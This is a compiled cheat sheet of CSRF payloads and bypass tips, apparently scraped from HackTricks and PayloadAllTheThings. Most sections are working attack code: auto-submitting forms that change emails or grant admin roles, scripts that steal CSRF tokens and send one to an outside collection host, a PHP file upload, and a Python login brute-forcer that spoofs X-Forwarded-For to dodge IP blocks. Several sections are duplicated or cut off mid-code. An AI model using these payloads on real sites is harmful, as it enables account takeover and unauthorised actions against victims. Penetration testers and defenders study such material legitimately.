# CSRF — Tips

85 tips, payloads and methodology notes.

## **Ajax POST request**

```html
<script> var xh if (window.XMLHttpRequest) { // code for IE7+, Firefox, Chrome, Opera, Safari xh = new XMLHttpRequest() } else { // code for IE6, IE5 xh = new ActiveXObject("Microsoft.XMLHTTP") } xh.withCredentials = true xh.open( "POST", "http://challenge01.root-me.org/web-client/ch22/?action=profile" ) xh.setRequestHeader("Content-type", "application/x-www-form-urlencoded") //to send proper header info (optional, but good to have as it may sometimes not work without this) xh.send("username=abcd&status=on") </script> <script> //JQuery version $.ajax({ type: "POST", url: "https://google.com", data: "param=value&param2=value2", }) </script>
```

> Source: HackTricks

---

## **GET using HTML tags**

```xml
<img src="http://google.es?param=VALUE" style="display:none" /> <h1>404 - Page not found</h1> The URL you are requesting is no longer available
```

Other HTML5 tags that can be used to automatically send a GET request are:

```html
<iframe src="..."></iframe> <script src="..."></script> <img src="..." alt="" /> <embed src="..." /> <audio src="..."> <video src="..."> <source src="..." type="..." /> <video poster="..."> <link rel="stylesheet" href="..." /> <object data="..."> <body background="..."> <style> body { background: url("..."); } </style> <bgsound src="..."> <track src="..." kind="subtitles" /> <input type="image" src="..." alt="Submit Button" /></bgsound> </body> </object> </video> </video> </audio>
```

> Source: HackTricks

---

## **POSTSteal CSRF token with Ajax and send a post with a form**

```html
<body onload="getData()"> <form id="form" action="http://google.com?param=VALUE" method="POST" enctype="multipart/form-data"> <input type="hidden" name="username" value="root" /> <input type="hidden" name="status" value="on" /> <input type="hidden" id="findtoken" name="token" value="" /> <input type="submit" value="valider" /> </form> <script> var x = new XMLHttpRequest() function getData() { x.withCredentials = true x.open("GET", "http://google.com?param=VALUE", true) x.send(null) } x.onreadystatechange = function () { if (x.readyState == XMLHttpRequest.DONE) { var token = x.responseText.match(/name="token" value="(.+)"/)[1] document.getElementById("findtoken").value = token document.getElementById("form").submit() } } </script> </body>
```

> Source: HackTricks

---

## **Steal CSRF Token and send a POST request using an iframe and a form**

```html
<iframe id="iframe" src="http://google.com?param=VALUE" width="500" height="500" onload="read()"></iframe> <script> function read() { var name = "admin2" var token = document.getElementById("iframe").contentDocument.forms[0].token.value document.writeln( '<form width="0" height="0" method="post" action="http://www.yoursebsite.com/check.php" enctype="multipart/form-data">' ) document.writeln( '<input id="username" type="text" name="username" value="' + name + '" />' ) document.writeln( '<input id="token" type="hidden" name="token" value="' + token + '" />' ) document.writeln( '<input type="submit" name="submit" value="Submit" />' ) document.writeln("</form>") document.forms[0].submit.click() } </script>
```

> Source: HackTricks

---

## **Steal CSRF Token and send a POST request**

```javascript function submitFormWithTokenJS(token) { var xhr = new XMLHttpRequest() xhr.open("POST", POST_URL, true) xhr.withCredentials = true // Send the proper header information along with the request xhr.setRequestHeader("Content-type", "application/x-www-form-urlencoded") // This is for debugging and can be removed xhr.onreadystatechange = function () { if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) { //console.log(xhr.responseText); } } xhr.send("token=" + token + "&otherparama=heyyyy") } function getTokenJS() { var xhr = new XMLHttpRequest() // This tells it to return the response as an HTML document xhr.responseType = "document" xhr.withCredentials = true // true on the end of here makes the call asynchronous xhr.open("GET", GET_URL, true) xhr.onload = function (e) { if (xhr.readyState === XMLHttpRequest.DONE && xhr.status === 200) { // Get the document from the response page = xhr.response // Get the input element input = page.getElementById("token") // Show the token //console.log("The token is: " + input.value); // Use the token to submit the form submitFormWithTokenJS(input.value) } } // Make the request xhr.send(null) } var GET_URL = …
```

> Source: HackTricks

---

## **Steal CSRF Token and send a Post request using an iframe, a form and Ajax**

```html
<form id="form1" action="http://google.com?param=VALUE" method="post" enctype="multipart/form-data"> <input type="text" name="username" value="AA" /> <input type="checkbox" name="status" checked="checked" /> <input id="token" type="hidden" name="token" value="" /> </form> <script type="text/javascript"> function f1() { x1 = document.getElementById("i1") x1d = x1.contentWindow || x1.contentDocument t = x1d.document.getElementById("token").value document.getElementById("token").value = t document.getElementById("form1").submit() } </script> <iframe id="i1" style="display:none" src="http://google.com?param=VALUE" onload="javascript:f1();"></iframe>
```

> Source: HackTricks

---

## **Steal token and send it using 2 iframes**

```html
<script> var token; function readframe1(){ token = frame1.document.getElementById("profile").token.value; document.getElementById("bypass").token.value = token loadframe2(); } function loadframe2(){ var test = document.getElementbyId("frame2"); test.src = "http://requestb.in/1g6asbg1?token="+token; } </script> <iframe id="frame1" name="frame1" src="http://google.com?param=VALUE" onload="readframe1()" sandbox="allow-same-origin allow-scripts allow-forms allow-popups allow-top-navigation" height="600" width="800"></iframe> <iframe id="frame2" name="frame2" sandbox="allow-same-origin allow-scripts allow-forms allow-popups allow-top-navigation" height="600" width="800"></iframe> <body onload="document.forms[0].submit()"> <form id="bypass" name"bypass" method="POST" target="frame2" action="http://google.com?param=VALUE" enctype="multipart/form-data"> <input type="text" name="username" value="z"> <input type="checkbox" name="status" checked=""> <input id="token" type="hidden" name="token" value="0000" /> <button type="submit">Submit</button> </form>
```

> Source: HackTricks

---

## CSRF with Socket.IO

```html
<script src="https://cdn.jsdelivr.net/npm/socket.io-client@2/dist/socket.io.js"></script> <script> let socket = io("http://six.jh2i.com:50022/test") const username = "admin" socket.on("connect", () => { console.log("connected!") socket.emit("join", { room: username, }) socket.emit("my_room_event", { data: "!flag", room: username, }) }) </script>
```

> Source: HackTricks

---

## Form GET request

```html
<html> <body> <script> history.pushState("", "", "/") </script> <form method="GET" action="https://victim.net/email/change-email"> <input type="hidden" name="email" value="some@email.com" /> <input type="submit" value="Submit request" /> </form> <script> document.forms[0].submit() </script> </body> </html>
```

> Source: HackTricks

---

## Form POST request

```html
<html> <body> <script> history.pushState("", "", "/") </script> <form method="POST" action="https://victim.net/email/change-email" id="csrfform"> <input type="hidden" name="email" value="some@email.com" autofocus onfocus="csrfform.submit();" /> <input type="submit" value="Submit request" /> <img src="x" onerror="csrfform.submit();" /> </form> <script> document.forms[0].submit() //Way 3 to autosubmit </script> </body> </html>
```

> Source: HackTricks

---

## Form POST request from within an iframe

```html
<--! expl.html --> <body onload="envia()"> <form method="POST" id="formulario" action="http://aplicacion.example.com/cambia_pwd.php"> <input type="text" id="pwd" name="pwd" value="otra nueva" /> </form> <body> <script> function envia() { document.getElementById("formulario").submit() } </script> <iframe src="2-1.html" style="position:absolute;top:-5000"> </iframe> <h1>Sitio bajo mantenimiento. Disculpe las molestias</h1> </body> </body>
```

> Source: HackTricks

---

## Form POST request through iframe

```html
<html> <body> <iframe style="display:none" name="csrfframe"></iframe> <form method="POST" action="/change-email" id="csrfform" target="csrfframe"> <input type="hidden" name="email" value="some@email.com" autofocus onfocus="csrfform.submit();" /> <input type="submit" value="Submit request" /> </form> <script> document.forms[0].submit() </script> </body> </html>
```

> Source: HackTricks

---

## Login CSRF chained with stored XSS

Login CSRF alone may be low impact, but chaining it with an authenticated stored XSS becomes powerful: force the victim to authenticate into an attacker-controlled account; once in that context, a stored XSS in an authenticated page executes and can steal tokens, hijack the session, or escalate privileges. - Ensure the login endpoint is CSRF-able (no per-session token or origin check) and no user interaction gates block it. - After forced login, auto-navigate to a page containing the attacker’s stored XSS payload. Minimal login-CSRF PoC:

```html
<html> <body> <form action="https://example.com/login" method="POST"> <input type="hidden" name="username" value="attacker@example.com" /> <input type="hidden" name="password" value="StrongPass123!" /> <input type="submit" value="Login" /> </form> <script> history.pushState('', '', '/'); document.forms[0].submit(); // Optionally redirect to a page with stored XSS in the attacker account // location = 'https://example.com/app/inbox'; </script> </body> </html>
```

> Source: HackTricks

---

## Stored CSRF via user-generated HTML

When rich-text editors or HTML injection are allowed, you can persist a passive fetch that hits a vulnerable GET endpoint. Any user who views the content will automatically perform the request with their cookies. - If the app uses a global CSRF token that is not bound to the user session, the same token may work for all users, making stored CSRF reliable across victims. Minimal example that changes the viewer’s email when loaded:

```html
<img src="https://example.com/account/settings?newEmail=attacker@example.com" alt="">
```

> Source: HackTricks

---

## multipart/form-data POST request

```javascript
myFormData = new FormData() var blob = new Blob(["<?php phpinfo(); ?>"], { type: "text/text" }) myFormData.append("newAttachment", blob, "pwned.php") fetch("http://example/some/path", { method: "post", body: myFormData, credentials: "include", headers: { "Content-Type": "application/x-www-form-urlencoded" }, mode: "no-cors", })
```

> Source: HackTricks

---

## multipart/form-data POST request v2

```javascript
// https://www.exploit-db.com/exploits/20009 var fileSize = fileData.length, boundary = "OWNEDBYOFFSEC", xhr = new XMLHttpRequest() xhr.withCredentials = true xhr.open("POST", url, true) // MIME POST request. xhr.setRequestHeader( "Content-Type", "multipart/form-data, boundary=" + boundary ) xhr.setRequestHeader("Content-Length", fileSize) var body = "--" + boundary + "\r\n" body += 'Content-Disposition: form-data; name="' + nameVar + '"; filename="' + fileName + '"\r\n' body += "Content-Type: " + ctype + "\r\n\r\n" body += fileData + "\r\n" body += "--" + boundary + "--" //xhr.send(body); xhr.sendAsBinary(body)
```

> Source: HackTricks

---

## CSRF Login Brute Force

The code can be used to brute-force a login form using a CSRF token (It's also using the header X-Forwarded-For to try to bypass a possible IP blacklisting): ```python import request import re import random URL = "http://10.10.10.191/admin/" PROXY = { "http": "127.0.0.1:8080"} SESSION_COOKIE_NAME = "BLUDIT-KEY" USER = "fergus" PASS_LIST="./words" def init_session(): #Return CSRF + Session (cookie) r = requests.get(URL) csrf = re.search(r'input type="hidden" id="jstokenCSRF" name="tokenCSRF" value="([a-zA-Z0-9]*)"', r.text) csrf = csrf.group(1) session_cookie = r.cookies.get(SESSION_COOKIE_NAME) return csrf, session_cookie def login(user, password): print(f"{user}:{password}") csrf, cookie = init_session() cookies = {SESSION_COOKIE_NAME: cookie} data = { "tokenCSRF": csrf, "username": user, "password": password, "save": "" } headers = { "X-Forwarded-For": f"{random.randint(1,256)}.{random.randint(1,256)}.{random.randint(1,256)}.{random.randint(1,256)}" } r = requests.post(URL, data=data, cookies=cookies, headers=headers, proxies=PROXY) if "Username or password incorrect" in r.text: return False else: print(f"FOUND {user} : {password}") return True with open(PASS_LIST, "r") as f: …
```

> Source: HackTricks

---

## Cross-Site Request Forgery (CSRF) Explained

**Cross-Site Request Forgery (CSRF)** lets an attacker trigger actions through a victim's authenticated browser session. The victim visits attacker-controlled content, which causes requests through JavaScript, forms, images, or other browser primitives while the browser supplies ambient credentials.

> Source: HackTricks

---

## Defending Against CSRF

Several countermeasures can be implemented to protect against CSRF attacks: - [**SameSite cookies**](hacking-with-cookies/index.html#samesite): This attribute prevents the browser from sending cookies along with cross-site requests. [More about SameSite cookies](hacking-with-cookies/index.html#samesite). - [**Cross-origin resource sharing**](cors-bypass.md): The CORS policy of the victim site can influence the feasibility of the attack, especially if the attack requires reading the response from the victim site. [Learn about CORS bypass](cors-bypass.md). - **User Verification**: Prompting for the user's password or solving a captcha can confirm the user's intent. - **Checking Referrer or Origin Headers**: Validating these headers can help ensure requests are coming from trusted sources. However, careful crafting of URLs can bypass poorly implemented checks, such as: - Using `http://mal.net?orig=http://example.com` (URL ends with the trusted URL) - Using `http://example.com.mal.net` (URL starts with the trusted URL) - **Modifying Parameter Names**: Altering the names of parameters in POST or GET requests can help in preventing automated attacks. - **CSRF Tokens**: Incorporating a …

> Source: HackTricks

---

## Common pitfalls of defenses

- SameSite pitfalls: `SameSite=Lax` still allows top-level cross-site navigations like links and form GETs, so many GET-based CSRFs remain possible. See cookie matrix in [Hacking with Cookies > SameSite](hacking-with-cookies/index.html#samesite). - Header checks: Validate `Origin` when present; if both `Origin` and `Referer` are absent, fail closed. Don’t rely on substring/regex matches of `Referer` that can be bypassed with lookalike domains or crafted URLs, and note the `meta name="referrer" content="never"` suppression trick. - Method overrides: Treat overridden methods (`_method` or override headers) as state-changing and enforce CSRF on the effective method, not just on POST. - Login flows: Apply CSRF protections to login as well; otherwise, login CSRF enables forced re-authentication into attacker-controlled accounts, which can be chained with stored XSS.

> Source: HackTricks

---

## Quick Check

When the action's response is not visible to the attacker, test for **blind CSRF** by observing side effects through a separate authenticated session, audit trail, or callback. You could **capture the request in Burp** and check CSRF protections, and to test from the browser you can click on **Copy as fetch** and check the request: <figure><img src="../images/image (11) (1) (1).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## **HEAD method bypass**

The first part of [**this CTF writeup**](https://github.com/google/google-ctf/tree/main/2023/quals/web-vegsoda/solution) explains that [Oak's source code](https://github.com/oakserver/oak/blob/main/router.ts#L281) routes **HEAD requests through GET handlers** while omitting the response body—a common behavior that is not unique to Oak. Instead of a separate handler for HEAD requests, the application invokes the GET handler and suppresses the body. Therefore, if a GET request is being limited, you could just **send a HEAD request that will be processed as a GET request**.

> Source: HackTricks

---

## Browser-to-localhost / internal service CSRF

Don't limit CSRF hunting to the target origin. Desktop agents, update daemons, browser helpers, wallet software, IDE/dev servers, and admin panels often expose HTTP APIs on `127.0.0.1`, `localhost`, `0.0.0.0`, or RFC1918 addresses and trust that **only the local user** can reach them. Classic CSRF normally abuses ambient credentials, but an **unauthenticated** loopback or internal API is still exploitable: the victim browser contributes its **network position** instead of a cookie. The Same-Origin Policy may prevent the attacker from reading the response, but it does not stop a CORS-safelisted request from reaching the service and triggering a side effect. During source review, correlate the following patterns across routes and server initialization rather than checking handlers in isolation:nces)</sup> During source review, correlate the following patterns across routes and server initialization rather than checking handlers in isolation: - State-changing command, script, sequence, device-control, or administrative routes with no authentication, authorization, CSRF token, or strict `Origin` validation. - `Origin` validation that reflects arbitrary origins, accepts `null`, or uses …

> Source: HackTricks

---

## CSRF token is verified by a cookie

Applications may implement CSRF protection by duplicating the token in both a cookie and a request parameter or by setting a CSRF cookie and verifying if the token sent in the backend corresponds to the cookie. The application validates requests by checking if the token in the request parameter aligns with the value in the cookie. However, this method is vulnerable to CSRF attacks if the website has flaws allowing an attacker to set a CSRF cookie in the victim's browser, such as a CRLF vulnerability. The attacker can exploit this by loading a deceptive image that sets the cookie, followed by initiating the CSRF attack. Below is an example of how an attack could be structured:

```html
<html> <body> <script> history.pushState("", "", "/") </script> <form action="https://example.com/my-account/change-email" method="POST"> <input type="hidden" name="email" value="asd&#64;asd&#46;asd" /> <input type="hidden" name="csrf" value="tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E" /> <input type="submit" value="Submit request" /> </form> <img src="https://example.com/?search=term%0d%0aSet-Cookie:%20csrf=tZqZzQ1tiPj8KFnO4FOAawq7UsYzDk8E" onerror="document.forms[0].submit();" /> </body> </html>
```

> [!TIP] …

> Source: HackTricks

---

## Client-side CSRF / CSPT2CSRF (modern SPA-driven CSRF)

Modern applications often build authenticated requests in frontend JavaScript using **user-controlled inputs** such as URL parameters, path segments, fragments, `postMessage` data, `localStorage`, or uploaded JSON/config files. If attacker-controlled data reaches a `fetch()`/XHR path sink, the browser ends up issuing a **same-origin** request from the victim origin, which means: - `SameSite` cookies are usually sent because the final request is same-site. - Frontend code may automatically append custom CSRF headers or bearer tokens for you. - `Origin` / `Referer` checks can look completely legitimate because the request is emitted by the trusted frontend. This turns path/URL manipulation into a CSRF primitive even when classic cross-site form PoCs fail. A common pattern is chaining a **user-controlled GET sink** into a second **authenticated POST/PUT/DELETE sink**. Quick hunting checklist: - Instrument `fetch` / XHR and search for `../`, `%2e%2e/`, encoded slashes, or attacker-controlled full paths. - Check whether a controlled GET sink can feed data into a second state-changing request. - Review SPAs that parse imported dashboards, themes, or config files and later concatenate …

> Source: HackTricks

---

## Content-Type change

According to [**this**](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS#simple_requests), in order to **avoid preflight** requests using **POST** method these are the allowed Content-Type values: - **`application/x-www-form-urlencoded`** - **`multipart/form-data`** - **`text/plain`** However, note that the **server logic may vary** depending on the **Content-Type** used so you should try the values mentioned and others like **`application/json`**_**,**_**`text/xml`**, **`application/xml`**_._ Example (from [here](https://brycec.me/posts/corctf_2021_challenges)) of sending JSON data as text/plain:

```html
<html> <body> <form id="form" method="post" action="https://phpme.be.ax/" enctype="text/plain"> <input name='{"garbageeeee":"' value='", "yep": "yep yep yep", "url": "https://webhook/"}' /> </form> <script> form.submit() </script> </body> </html>
```

> Source: HackTricks

---

## Custom header token bypass

If the request is adding a **custom header** with a **token** to the request as **CSRF protection method**, then: - Test the request without the **custom token and the header.** - Test the request with exact **same length but different token**.

> Source: HackTricks

---

## From POST to GET (method-conditioned CSRF validation bypass)

Some applications only enforce CSRF validation on POST while skipping it for other verbs. A common anti-pattern in PHP looks like:

```php
public function csrf_check($fatal = true) { if ($_SERVER['REQUEST_METHOD'] !== 'POST') return true; // GET, HEAD, etc. bypass CSRF // ... validate __csrf_token here ... }
```

If the vulnerable endpoint also accepts parameters from $_REQUEST, you can reissue the same action as a GET request and omit the CSRF token entirely. This converts a POST-only action into a GET action that succeeds without a token. Example: - Original POST with token (intended):

```http
POST /index.php?module=Home&action=HomeAjax&file=HomeWidgetBlockList HTTP/1.1 Content-Type: application/x-www-form-urlencoded __csrf_token=sid:...&widgetInfoList=[{"widgetId":"https://attacker<img src onerror=alert(1)>","widgetType":"URL"}]
```

- Bypass by switching to GET (no token):

```http
GET /index.php?module=Home&action=HomeAjax&file=HomeWidgetBlockList&widgetInfoList=[{"widgetId":"https://attacker<img+src+onerror=alert(1)>","widgetType":"URL"}] HTTP/1.1
```

Notes: - This pattern frequently appears alongside reflected XSS where responses are incorrectly served as text/html instead of …

> Source: HackTricks

---

## Lack of token

Applications might implement a mechanism to **validate tokens** when they are present. However, a vulnerability arises if the validation is skipped altogether when the token is absent. Attackers can exploit this by **removing the parameter** that carries the token, not just its value. This allows them to circumvent the validation process and conduct a Cross-Site Request Forgery (CSRF) attack effectively. Moreover, some implementations only check that the parameter exists but don’t validate its content, so an **empty token value is accepted**. In that case, simply submitting the request with `csrf=` is enough: ```http POST /admin/users/role HTTP/2 Host: example.com Content-Type: application/x-www-form-urlencoded username=guest&role=admin&csrf= ``` Minimal auto-submitting PoC (hiding navigation with history.pushState): ```html <html> <body> <form action="https://example.com/admin/users/role" method="POST"> <input type="hidden" name="username" value="guest" /> <input type="hidden" name="role" value="admin" /> <input type="hidden" name="csrf" value="" /> <input type="submit" value="Submit request" /> </form> <script>history.pushState('', '', '/'); document.forms[0].submit();</script> …
```

> Source: HackTricks

---

## Method bypass

If the request is using a "**weird**" **method**, check if the **method override** functionality is working. For example, if it's using a **PUT/DELETE/PATCH** method you can try to use a **POST** and send an override, e.g. `https://example.com/my/dear/api/val/num?_method=PUT`. This can also work by sending the **`_method` parameter inside a POST body** or using override **headers**: - `X-HTTP-Method` - `X-HTTP-Method-Override` - `X-Method-Override` Common in frameworks like **Laravel**, **Symfony**, **Express**, and others. Developers sometimes skip CSRF on non-POST verbs assuming browsers can’t issue them; with overrides, you can still reach those handlers via POST. Example request and HTML PoC:

```http
POST /users/delete HTTP/1.1 Host: example.com Content-Type: application/x-www-form-urlencoded username=admin&_method=DELETE
```

```html
<form method="POST" action="/users/delete"> <input name="username" value="admin"> <input type="hidden" name="_method" value="DELETE"> <button type="submit">Delete User</button> </form>
```

> Source: HackTricks

---

## Referrer / Origin check bypass

**Avoid Referrer header** Applications may validate the 'Referer' header only when it's present. To prevent a browser from sending this header, the following HTML meta tag can be used: ```xml <meta name="referrer" content="never"> ``` This ensures the `Referer` header is omitted, potentially bypassing validation checks in some applications. **Regexp bypasses** To place the trusted domain string inside a query parameter that will appear in the `Referer`, use a URL such as the following:d To place the trusted domain string inside a query parameter that will appear in the `Referer`, use a URL such as the following: ```html <html> <head> <meta name="referrer" content="unsafe-url" /> </head> <body> <script> history.pushState("", "", "/") </script> <form action="https://ac651f671e92bddac04a2b2e008f0069.web-security-academy.net/my-account/change-email" method="POST"> <input type="hidden" name="email" value="asd&#64;asd&#46;asd" /> <input type="submit" value="Submit request" /> </form> <script> // You need to set this or the domain won't appear in the query of the referer header history.pushState( "", "", "?ac651f671e92bddac04a2b2e008f0069.web-security-academy.net" ) …
```

> Source: HackTricks

---

## Upload gadget to CSPT2CSRF

A recent variant is to upload a file that is **accepted by server-side validation** but is still **valid JSON for the frontend**. If the frontend later `JSON.parse()`s the uploaded file and concatenates one field into an API path, simply viewing or importing that file can trigger an authenticated same-origin CSRF. Minimal gadget ideas:

```json
{"aaa":"WEBP","_id":"../../../../admin/users/promote"}
```

```json
{ "id": "../CSPT_PAYLOAD", "%PDF": "1.4" }
```

The first shape abuses validators that only look for `WEBP` magic bytes at a fixed offset. The second abuses PDF checks that only require `%PDF` near the beginning of the file.

> Source: HackTricks

---

## Csrf

Bypassing CSRF Validations: To prevent the application from being redirected to a random URL, applications implement CSRF Tokens. Issuing a CSRF token does not mean the application is secure from CSRF:-

---

## Csrf

… closely into CSRF tokens, they might have a static & a dynamic value. Try sending the modified request only with the static value of the CSRF token. Check if all of its content is validated properly. Testing CSRF On Application : • Csrf Normal • Change Method To GET-Based • Change Value Of CSRF-Token To undefined • Delete CSRF Token Value Or Delete Token Parameter • Use The same CSRF Value In Different Accounts • Replace Value CSRF Token with Same Length Characters • Change Content-Type from application/json to text/plain • Use Vulnerable-Subdomain To Bypass CSRF Token

---

## Csrf

… re the Upload form Request. 2. Create POC with Burp CSRF POC generator. 3. Open that POC html file in different account in different browser 4. And see if File upload is successful in another account. Reports:- CSRF token not unique and can be altered with csrfmiddlewaretoken https://hackerone.com/reports/2513333 CSRF token not tied to user session 1. create account A and B 2. change the some info on A and writedown CSRF token and drop the request 3. attempt to update the same info on B and swap CSRF token of A

---

## Cross-Site Request Forgery

> Cross-Site Request Forgery (CSRF/XSRF) is an attack that forces an end user to execute unwanted actions on a web application in which they're currently authenticated. CSRF attacks specifically target state-changing requests, not theft of data, since the attacker has no way to see the response to the forged request. - OWASP

> Source: PayloadAllTheThings

---

## Cross-Site Request Forgery — Methodology

When you are logged in to a certain site, you typically have a session. The identifier of that session is stored in a cookie in your browser, and is sent with every request to that site. Even if some other site triggers a request, the cookie is sent along with the request and the request is handled as if the logged in user performed it.

> Source: PayloadAllTheThings

---

## HTML POST - AutoSubmit - No User Interaction

```html
<form id="autosubmit" action="http://www.example.com/api/setusername" enctype="text/plain" method="POST"> <input name="username" type="hidden" value="CSRFd" /> <input type="submit" value="Submit Request" /> </form> <script> document.getElementById("autosubmit").submit(); </script>
```

> Source: PayloadAllTheThings

---

## HTML POST - Requiring User Interaction

```html
<form action="http://www.example.com/api/setusername" enctype="text/plain" method="POST"> <input name="username" type="hidden" value="CSRFd" /> <input type="submit" value="Submit Request" /> </form>
```

> Source: PayloadAllTheThings

---

## HTML POST - multipart/form-data With File Upload - Requiring User Interaction

```html
<script> function launch(){ const dT = new DataTransfer(); const file = new File( [ "CSRF-filecontent" ], "CSRF-filename" ); dT.items.add( file ); document.xss[0].files = dT.files; document.xss.submit() } </script> <form style="display: none" name="xss" method="post" action="<target>" enctype="multipart/form-data"> <input id="file" type="file" name="file"/> <input type="submit" name="" value="" size="0" /> </form> <button value="button" onclick="launch()">Submit Request</button>
```

> Source: PayloadAllTheThings

---

## JSON GET - Simple Request

```html
<script> var xhr = new XMLHttpRequest(); xhr.open("GET", "http://www.example.com/api/currentuser"); xhr.send(); </script>
```

> Source: PayloadAllTheThings

---

## JSON POST - Complex Request

```html
<script> var xhr = new XMLHttpRequest(); xhr.open("POST", "http://www.example.com/api/setrole"); xhr.withCredentials = true; xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8"); xhr.send('{"role":admin}'); </script>
```

> Source: PayloadAllTheThings

---

## JSON POST - Simple Request

With XHR :

```html
<script> var xhr = new XMLHttpRequest(); xhr.open("POST", "http://www.example.com/api/setrole"); //application/json is not allowed in a simple request. text/plain is the default xhr.setRequestHeader("Content-Type", "text/plain"); //You will probably want to also try one or both of these //xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded"); //xhr.setRequestHeader("Content-Type", "multipart/form-data"); xhr.send('{"role":admin}'); </script>
```

With autosubmit send form, which bypasses certain browser protections such as the Standard option of [Enhanced Tracking Protection](https://support.mozilla.org/en-US/kb/enhanced-tracking-protection-firefox-desktop?as=u&utm_source=inproduct#w_standard-enhanced-tracking-protection) in Firefox browser :

```html
<form id="CSRF_POC" action="www.example.com/api/setrole" enctype="text/plain" method="POST"> // this input will send : {"role":admin,"other":"="} <input type="hidden" name='{"role":admin, "other":"' value='"}' /> </form> <script> document.getElementById("CSRF_POC").submit(); </script>
```

> Source: PayloadAllTheThings

---

## CSRF — Token Bypass Techniques — Bypass techniques

- No CSRF token present at all
- Send request with blank CSRF token value
- Delete CSRF token parameter entirely
- Send random token of same length
- Send random token of length ± 1
- Use attacker's CSRF token in victim's session
- Change method POST → GET and remove token
- Change Content-Type: application/json → text/plain
- Use another user's valid token
- Decode CSRF token and increment/predict next value
- CSRF token stealing via XSS/HTMLi/CORS
- Clickjacking to bypass strong CSRF token
- Type Juggling — set token to null or add null bytes
- Check if CSRF token is sent over HTTP or to 3rd party
- Double submit token + CRLF injection
- If PUT/DELETE: try POST /path?_method=PUT
- Suppress Referrer: <meta name='referrer' content='never'>

---

## Tools

* [0xInfection/XSRFProbe](https://github.com/0xInfection/XSRFProbe) - The Prime Cross Site Request Forgery Audit and Exploitation Toolkit.

---

## Methodology

![CSRF_cheatsheet](https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Cross-Site%20Request%20Forgery/Images/CSRF-CheatSheet.png)

When you are logged in to a certain site, you typically have a session. The identifier of that session is stored in a cookie in your browser, and is sent with every request to that site. Even if some other site triggers a request, the cookie is sent along with the request and the request is handled as if the logged in user performed it.

---

## Methodology — HTML GET - Requiring User Interaction

```html
<a href="http://www.example.com/api/setusername?username=CSRFd">Click Me</a>
```

---

## Methodology — HTML POST - Requiring User Interaction

```html
<form action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
 <input name="username" type="hidden" value="CSRFd" />
 <input type="submit" value="Submit Request" />
</form>
```

---

## Methodology — HTML POST - AutoSubmit - No User Interaction

```html
<form id="autosubmit" action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
 <input name="username" type="hidden" value="CSRFd" />
 <input type="submit" value="Submit Request" />
</form>
 
<script>
 document.getElementById("autosubmit").submit();
</script>
```

---

## Methodology — HTML POST - multipart/form-data With File Upload - Requiring User Interaction

```html
<script>
function launch(){
    const dT = new DataTransfer();
    const file = new File( [ "CSRF-filecontent" ], "CSRF-filename" );
    dT.items.add( file );
    document.xss[0].files = dT.files;

    document.xss.submit()
}
</script>

<form style="display: none" name="xss" method="post" action="<target>" enctype="multipart/form-data">
<input id="file" type="file" name="file"/>
<input type="submit" name="" value="" size="0" />
</form>
<button value="button" onclick="launch()">Submit Request</button>
```

---

## Methodology — JSON GET - Simple Request

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("GET", "http://www.example.com/api/currentuser");
xhr.send();
</script>
```

---

## Methodology — JSON POST - Complex Request

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xhr.send('{"role":admin}');
</script>
```

---

## Cross-Site Request Forgery (CSRF) Explained — Quick Check

When the action's response is not visible to the attacker, test for **blind CSRF** by observing side effects through a separate authenticated session, audit trail, or callback.

You could **capture the request in Burp** and check CSRF protections, and to test from the browser you can click on **Copy as fetch** and check the request:

<figure><img src="../images/image (11) (1) (1).png" alt=""><figcaption></figcaption></figure>

---

## Cross-Site Request Forgery (CSRF) Explained — Defending Against CSRF

Several countermeasures can be implemented to protect against CSRF attacks:

- [**SameSite cookies**](hacking-with-cookies/index.html#samesite): This attribute prevents the browser from sending cookies along with cross-site requests. [More about SameSite cookies](hacking-with-cookies/index.html#samesite).
- [**Cross-origin resource sharing**](cors-bypass.md): The CORS policy of the victim site can influence the feasibility of the attack, especially if the attack requires reading the response from the victim site. [Learn about CORS bypass](cors-bypass.md).
- **User Verification**: Prompting for the user's password or solving a captcha can confirm the user's intent.
- **Checking Referrer or Origin Headers**: Validating these headers can help ensure requests are coming from trusted sources. However, careful crafting of URLs can bypass poorly implemented checks, such as:
  - Using `http://mal.net?orig=http://example.com` (URL ends with the trusted URL)
  - Using `http://example.com.mal.net` (URL starts with the trusted URL)
- **Modifying Parameter Names**: Altering the names of parameters in POST or GET requests can help in preventing automated attacks.
- **CSRF Tokens**: Incorporating a unique CSRF token in each session and requiring this token in subsequent requests can significantly mitigate the risk of CSRF. The effectiveness of the token can be enhanced by enforcing CORS.

Understanding and implementing these defenses is crucial for maintaining the security and integrity of web applications.

#### Common pitfalls of defenses

- SameSite pitfalls: `SameSite=Lax` still allows top-level cross-site navigations like links and form GETs, so many GET-based CSRFs remain possible. See cookie matrix in [Hacking with Cookies > SameSite](hacking-with-cookies/index.html#samesite).
- Header checks: Validate `Origin` when present; if both `Origin` and `Referer` are absent, fail closed. Don’t rely on substring/regex matches of `Referer` that can be bypassed with lookalike domains or crafted URLs, and note the `meta name="referrer" content="never"` suppression trick.
- Method overrides: Treat overridden methods (`_method` or override headers) as state-changing and enforce CSRF on the effective method, not just on POST.
- Login flows: Apply CSRF protections to login as well; otherwise, login CSRF enables forced re-authentication into attacker-controlled accounts, which can be chained with stored XSS.

---

## Defences Bypass — From POST to GET (method-conditioned CSRF validation bypass)

Some applications only enforce CSRF validation on POST while skipping it for other verbs. A common anti-pattern in PHP looks like:

```php
public function csrf_check($fatal = true) {
  if ($_SERVER['REQUEST_METHOD'] !== 'POST') return true; // GET, HEAD, etc. bypass CSRF
  // ... validate __csrf_token here ...
}
```

If the vulnerable endpoint also accepts parameters from $_REQUEST, you can reissue the same action as a GET request and omit the CSRF token entirely. This converts a POST-only action into a GET action that succeeds without a token.

Example:

- Original POST with token (intended):
  
  ```http
  POST /index.php?module=Home&action=HomeAjax&file=HomeWidgetBlockList HTTP/1.1
  Content-Type: application/x-www-form-urlencoded

